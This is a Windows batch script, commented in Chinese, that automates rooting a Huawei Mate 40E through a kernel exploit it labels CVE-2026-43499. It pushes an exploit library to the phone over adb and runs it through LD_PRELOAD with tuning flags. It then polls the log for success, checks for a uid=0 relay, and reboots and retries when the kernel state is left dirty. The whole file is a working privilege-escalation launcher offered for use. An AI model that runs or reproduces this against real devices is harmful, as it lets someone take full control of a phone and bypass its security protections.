@echo off
setlocal enabledelayedexpansion
title OCE-AN50 一键 root - Mate 40E / CVE-2026-43499
cd /d "%~dp0"

rem ============================================================
rem  Mate 40E (OCE-AN50 / kirin990E / HarmonyOS 4.2.0.192 / Linux 5.10.43)
rem  移植自 LIO-AL00 一键 root, 偏移表一致; ashmem 节点按 OCE 修正.
rem ============================================================

set "ADB=%~dp0..\adb.exe"
if not exist "%ADB%" set "ADB=adb"
set "ROUNDS=3"
if not "%~1"=="" set "ROUNDS=%~1"
set "OUTF=%TEMP%\oce_exp.txt"
set "ENVSTR=LD_PRELOAD=/data/local/tmp/cve.so EXP_LOG=1 ROOTSVC=1 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 EXPLOIT_ATTEMPTS=8 /system/bin/true"

set "LOGDIR=%~dp0logs"
if not exist "%LOGDIR%" mkdir "%LOGDIR%"
set "LOG=%LOGDIR%\root_%RANDOM%%RANDOM%.log"
> "%LOG%" echo [oce-an50] %DATE% %TIME% ROUNDS=%ROUNDS%

echo ============================================================
echo    OCE-AN50 (Mate 40E) 一键 root   CVE-2026-43499
echo ============================================================
echo    重试轮数: %ROUNDS%
echo    日志    : %LOG%
echo.

rem ---------- 0. 设备检查 ----------
"%ADB%" get-state >nul 2>&1
if errorlevel 1 goto :NODEV
echo   设备属性:
"%ADB%" shell "getprop ro.product.model; getprop ro.build.display.id; cat /proc/version"
echo.

rem ---------- 1. 已有 root 就跳过 ----------
echo ---------- [1] 检查是否已有 root 通道 ----------
"%ADB%" push "%~dp0bin\hu" /data/local/tmp/hu >nul 2>&1
"%ADB%" shell chmod 755 /data/local/tmp/hu >nul 2>&1
"%ADB%" shell "/data/local/tmp/hu -c id" > "%TEMP%\oce_id.txt" 2>nul
findstr /c:"uid=0" "%TEMP%\oce_id.txt" >nul 2>&1
if not errorlevel 1 (
  echo   [i] relay 还活着, 已经是 root
  type "%TEMP%\oce_id.txt"
  goto :OK
)

rem ---------- 2. 提权 ----------
set /a ROUND=0
:TRY
set /a ROUND+=1
if %ROUND% GTR %ROUNDS% goto :GIVEUP
echo.
echo ---------- [2] 提权  第 %ROUND%/%ROUNDS% 轮 ----------

rem exploit 退出时会删掉自己的 .so, 每轮必须重新推
"%ADB%" push "%~dp0bin\cve-2026-43499" /data/local/tmp/cve.so >nul 2>&1
"%ADB%" shell rm -f /data/local/tmp/exp.log /data/local/tmp/.cve_miscfops_poison >nul 2>&1

echo   启动 exploit (后台, 约 20~60 秒)...
> "%OUTF%" echo.
"%ADB%" shell "%ENVSTR% >/dev/null 2>&1 & echo LAUNCHED" >nul 2>&1

set /a WAIT=0
:POLL
ping -n 6 127.0.0.1 >nul
set /a WAIT+=5
"%ADB%" shell "cat /data/local/tmp/exp.log" > "%OUTF%" 2>nul
findstr /c:"exploit completed" "%OUTF%" >nul 2>&1 && goto :DONE
findstr /c:"exploit failed" "%OUTF%" >nul 2>&1 && goto :DONE
if %WAIT% LSS 180 goto :POLL

:DONE
type "%OUTF%" >> "%LOG%"
findstr /c:"exploit completed" "%OUTF%" >nul 2>&1
if errorlevel 1 goto :NO_ROOT
findstr /c:"redirect live" "%OUTF%" >nul 2>&1
if errorlevel 1 goto :NO_ROOT
findstr /c:"root=1" "%OUTF%" >nul 2>&1
if errorlevel 1 goto :NO_ROOT
echo   [OK] exploit 报成功 (redirect live + root=1)

rem ---------- 3. 验证 root 通道 ----------
"%ADB%" push "%~dp0bin\hu" /data/local/tmp/hu >nul 2>&1
"%ADB%" shell chmod 755 /data/local/tmp/hu >nul 2>&1
"%ADB%" shell "/data/local/tmp/hu -c id" > "%TEMP%\oce_id.txt" 2>nul
findstr /c:"uid=0" "%TEMP%\oce_id.txt" >nul 2>&1
if errorlevel 1 (
  echo   [!] exploit 成功但 hu 还没连上, 等 10 秒再试一次
  ping -n 12 127.0.0.1 >nul
  "%ADB%" push "%~dp0bin\hu" /data/local/tmp/hu >nul 2>&1
  "%ADB%" shell chmod 755 /data/local/tmp/hu >nul 2>&1
  "%ADB%" shell "/data/local/tmp/hu -c id" > "%TEMP%\oce_id.txt" 2>nul
  findstr /c:"uid=0" "%TEMP%\oce_id.txt" >nul 2>&1
  if errorlevel 1 (
    echo   [!] hu 仍不可用, 但内核里已经是 root; 重跑本脚本即可
    goto :NO_ROOT
  )
)
echo   [OK] root 通道:
type "%TEMP%\oce_id.txt"
goto :OK

:NO_ROOT
echo   [x] 本轮没拿到 root
if %ROUND% GEQ %ROUNDS% goto :GIVEUP
echo   重启设备后重试 (失败的尝试可能弄脏 misc_fops, 必须换 boot)
"%ADB%" reboot >nul 2>&1
ping -n 30 127.0.0.1 >nul
set /a BOOTWAIT=0
:WAITBOOT
"%ADB%" shell getprop sys.boot_completed > "%TEMP%\oce_bc.txt" 2>nul
findstr /r /c:"^1" "%TEMP%\oce_bc.txt" >nul 2>&1 && goto :BOOTED
set /a BOOTWAIT+=1
if !BOOTWAIT! GEQ 40 goto :BOOTSTUCK
ping -n 6 127.0.0.1 >nul
goto :WAITBOOT
:BOOTED
echo   已开机, 继续
goto :TRY

:OK
echo.
echo ============================================================
echo   提权完成. 常用命令:
echo     10_root.bat id                以 root 执行一条命令
echo     10_root.bat getenforce        看 SELinux 显示值 (会显示 Enforcing)
echo.
echo   说明: reboot 后失效, 每次开机重跑本脚本.
echo   日志: %LOG%
echo ============================================================
echo.
pause
exit /b 0

:NODEV
echo   [X] 找不到设备: 请确认 USB 调试已开, 且已授权本机
echo.
pause
exit /b 1

:BOOTSTUCK
echo.
echo   [X] 等设备开机超时 (约 4 分钟)
echo   请手动看一眼手机屏幕: 可能需要解锁 / 点一下 "允许USB调试"
echo   然后重跑本脚本.
echo   日志: %LOG%
echo.
pause
exit /b 1

:GIVEUP
echo.
echo ============================================================
echo   [FAIL] %ROUNDS% 轮都没成功
echo   建议: 冷却 10~15 分钟再跑; 先跑 00_check.bat 看状态
echo   日志: %LOG%
echo ============================================================
echo.
pause
exit /b 1
